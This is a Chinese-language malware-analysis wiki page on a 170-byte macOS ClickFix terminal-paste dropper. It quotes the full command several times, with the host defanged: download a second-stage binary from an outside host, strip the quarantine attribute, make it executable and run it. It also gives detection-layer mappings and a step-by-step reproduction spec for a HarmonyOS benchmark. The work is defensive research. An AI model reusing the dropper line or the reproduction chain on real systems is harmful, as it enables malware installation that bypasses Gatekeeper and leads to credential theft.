---
title: "[sample] ClickFix_macOS_TmpUpdateDropper_58cb0b62（170字节macOS ClickFix终端单行下载器：落地TMPDIR清除隔离并直接执行）"
category: ClickFix
platform: macOS
family: ClickFix-macOSDropper
sha256: 58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a
archive_sha256: f3052ecf4fd600e70d16b7cd9717c74afd990c02568c0405204a4dffbf7b8078
first_seen: 2025-2026
parent_event: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] 假验证页识别macOS诱导终端粘贴命令投递MacSync与AMOS.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\58cb0b629ff837a8\\inner_extracted\\58cb0b62_58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a.sh"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a.zip"
attack_surface: ["macos_clickfix_terminal_paste", "unsigned_binary_fetch", "tmpdir_staging"]
coercion_mechanisms: ["clickfix_paste_to_terminal"]
evasion_techniques: ["xattr_quarantine_strip", "tmpdir_update_staging", "minimal_two_stage_dropper"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, ClickFix, ClickFix-macOSDropper]
created: 2026-12-06
updated: 2026-12-06
track: ClickFix命令诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] 假验证页识别macOS诱导终端粘贴命令投递MacSync与AMOS.md"
deception_subtype: clickfix_clipboard_lure
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
behavior_5class: "ClickFix·终端粘贴命令诱导"
harmony_demo_mapping: "ClickFix·终端粘贴命令诱导：ArkWeb 假验证页→复制单行 /bin/sh 命令→终端模拟器粘贴执行→cd ${TMPDIR:-/tmp} 下载 update、xattr 清隔离、chmod +x 直接运行。鸿蒙 PC 等效复现：未知可执行文件落到应用临时目录→去除来源标记（清除隔离/来源属性）→直接拉起执行，不在持久目录留痕。"
---
# [sample] ClickFix_macOS_TmpUpdateDropper_58cb0b62（170字节macOS ClickFix终端单行下载器：落地TMPDIR清除隔离并直接执行）

> **一句话核心结论**：170 字节标准 macOS ClickFix 终端粘贴载荷，切换至临时目录后从 `54654[.]alphacinder[.]digital/apps.bin` 下载二阶段二进制存为 `update`，立即调用 `xattr -c` 清除 macOS Gatekeeper 隔离标记并赋权执行。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256（字节级实算） | `58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a` |
| 威胁家族 / 平台 | **ClickFix-macOSDropper** / macOS |
| 归属主线 / 挂接母页 | ClickFix / [[[事件] 假验证页识别macOS诱导终端粘贴命令投递MacSync与AMOS]] |
| 归档内文件名 / 体积 | `58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a.sh` / `170` 字节 |
| 载荷形态 / 签名链 | `Script/Text` / `无签名/脚本` (`id=N/A`) |
| 静态行为特征命中 | `quarantine_bypass, remote_stage_fetch` |
| 本地样本实体路径 | [58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/58cb0b629ff837a8/inner_extracted/58cb0b62_58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a.sh) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\58cb0b629ff837a8\inner_extracted\58cb0b62_58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a.sh`) |

## 2. 实测逆向证据与攻击手法剖析

- **ClickFix 终端链路最小化载荷实证**：脚本完整呈现 macOS ClickFix 攻击链中最经典的三步范式——远程拉取伪装成 `update` 的无签名二进制至临时目录 → 清除 `com.apple.quarantine` 扩展属性绕过 Gatekeeper 拦截 → 立即启动后续假密码框与钥匙串窃密进程。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `page-tagger` / `3B-Agent` | 在上游网页剪贴板写入“打开 Terminal 粘贴修复命令”阶段结合剪贴板静态检测即时拦截 | **直接命中** |
| `HSDR` | 监测终端进程向临时目录下载可执行文件、调用 `xattr -c` 清除隔离标志并立即运行 | **直接命中** |
| `SG` | 静态脚本直接命中远程下载可执行文件 + 清除扩展属性 + 立即执行三联特征 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_clickfix_terminal_paste`, `macos_quarantine_bypass`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`clickfix_copy_paste_terminal_coaching`
- **对抗规避手法（`evasion_techniques`）**：`170_byte_shell_dropper`, `tmpdir_update_staging`, `xattr_quarantine_strip`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`clickfix_clipboard_lure`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 样本是 170 字节的纯明文 shell 文本，没有加密、加壳或二进制混淆，静态文本层可以直接判断下载、清除扩展属性、执行的语义，因此保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/58cb0b629ff837a8/inner_extracted/58cb0b62_58cb0b629ff837a841f5ff070bff443e9dccc7e10ee2cab1805d994816efc00a.sh)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：该样本是 macOS 的 ClickFix 终端粘贴载荷，只有 170 字节，且字节层面完整可见：它切换至 ${TMPDIR:-/tmp}，用 curl 拉取 hxxps://54654[.]alphacinder[.]digital/apps[.]bin 并保存为 update，再通过 xattr -c 清除隔离属性、chmod +x 赋权后立即执行。载荷本身不含 UI 文本、假密码弹窗或网页表单，其诱导性依赖上层假验证页引导用户手动粘贴该命令；远端二阶段 apps.bin 没有落入取证范围，因此家族归属无法依据本地字节证实。静态分析边界清晰：一段 shell 明文可以被深度核验，但远端二阶段二进制的行为不可见，只能判定为两阶段下载器行为链。

**本地磁盘实测证据锚点**：
- 实测载荷全文为 170 字节：/bin/sh -c 'cd "${TMPDIR:-/tmp}" && curl -fsSL hxxps://54654[.]alphacinder[.]digital/apps[.]bin -o update && xattr -c update 2>/dev/null || true && chmod +x update && ./update'。
- 脚本先进入 ${TMPDIR:-/tmp}，再用 curl -fsSL 从 hxxps://54654[.]alphacinder[.]digital/apps[.]bin 下载二阶段文件并命名为 update，然后用 xattr -c 清除该文件的扩展属性（包含 com.apple.quarantine），接着 chmod +x update 为其赋权，最后立即执行 ./update。
- ground_truth 记录 has_pwd_input: false，且 is_macho/is_pe 均为 false，这说明样本内没有假密码弹窗或网页登录框文本；它属于纯终端粘贴型下载器，诱骗闭环位于上层假验证页，不在本载荷字节内。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 标注的 archive_sha256: f3052ecf4fd600e70d16b7cd9717c74afd990c02568c0405204a4dffbf7b8078 在 ground_truth 中找不到对应的归档哈希字段，因此无法按字节核验。
- 原 MD 的 local_sample_path 与 local_archive_path 都指向 .zip 归档，但实测落盘的是解包后的 170 字节 .sh（自动化 E1 已修正为指向 inner_extracted），MD 没有体现内层解包路径。
- 二阶段 apps[.]bin 没有纳入取证范围；原 MD 通过 parent_event 联想出的 MacSync/AMOS 家族归属，在 ground_truth 里没有字节证据支撑。
- 自动化标记 E8-MISSING-SOURCE-POOL：原 MD 缺少样本来源池与溯源字段，样本的信源可追溯性不完整。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`ClickFix·终端粘贴命令诱导`
- **方案 A 归属赛道**：`ClickFix命令诱导`（细分类型：`clickfix_clipboard_lure`）
- **对应鸿蒙 PC 模拟目标**：ClickFix·终端粘贴命令诱导：ArkWeb 假验证页→复制单行 /bin/sh 命令→终端模拟器粘贴执行→cd ${TMPDIR:-/tmp} 下载 update、xattr 清隔离、chmod +x 直接运行。鸿蒙 PC 等效复现：未知可执行文件落到应用临时目录→去除来源标记（清除隔离/来源属性）→直接拉起执行，不在持久目录留痕。
- **界面诱骗规格（UI 复现要素）**：样本本体为 170 字节纯命令文本，不含任何 UI 素材；命令零伪装、无 echo 话术，诱骗界面完全在网页侧（本样本未采集）。[同族参考] 这类 ClickFix 假验证页通常显示「验证你是人类 / 修复下载错误」并配「复制命令」按钮，用户粘贴后命令即在终端静默执行，全程无二次确认。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 用户在假验证页点击后，这条单行命令被写入剪贴板（ClickFix 标准入口；网页本体不在本样本内）。
- Step 2 (身份伪装/绕过): 命令以 /bin/sh -c 包裹、无任何提示文本，粘贴进终端即执行，不触发任何 GUI 授权对话。
- Step 3 (诱骗界面与交互): cd "${TMPDIR:-/tmp}" 切入易失临时目录，再用 curl -fsSL 从 hxxps://54654[.]alphacinder[.]digital/apps[.]bin 下载 update，静默无输出。
- Step 4 (关键系统API/命令调用): xattr -c update 2>/dev/null || true 抹除 quarantine 扩展属性，规避 Gatekeeper 隔离位；chmod +x update && ./update 无签名/哈希校验直接执行。
- Step 5 (窃密/持久化/外传): 二阶段 apps[.]bin 载荷未获取（样本仅 170 字节）；[同族参考] 按 ClickFix→MacSync/AMOS 系链路补全下游假密码弹窗、钥匙串/浏览器凭据窃取与持久化。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- 全 170 字节命令实测：/bin/sh -c 'cd "${TMPDIR:-/tmp}" && curl -fsSL hxxps://54654[.]alphacinder[.]digital/apps[.]bin -o update && xattr -c update 2>/dev/null || true && chmod +x update && ./update'
- xattr -c update 抹除 quarantine 隔离扩展属性（规避 Gatekeeper 首启拦截）
- chmod +x update && ./update：下载后无签名/哈希校验即执行，属典型最小二段式 dropper
- 落地路径 ${TMPDIR:-/tmp} 为易失临时目录，不写 LaunchAgent/不落持久路径（攻击面 metadata：tmpdir_staging、unsigned_binary_fetch）

> **静态 vs 动态边界诚实声明**：170 字节命令本体（defanged 下载域名、xattr -c、chmod +x、./update）为全字节静态实证；apps[.]bin 二阶段载荷未获取、无法解包分析，其后行为按 ClickFix 同族动态参考标注。
<!-- HARMONYOS_REPRO_END -->
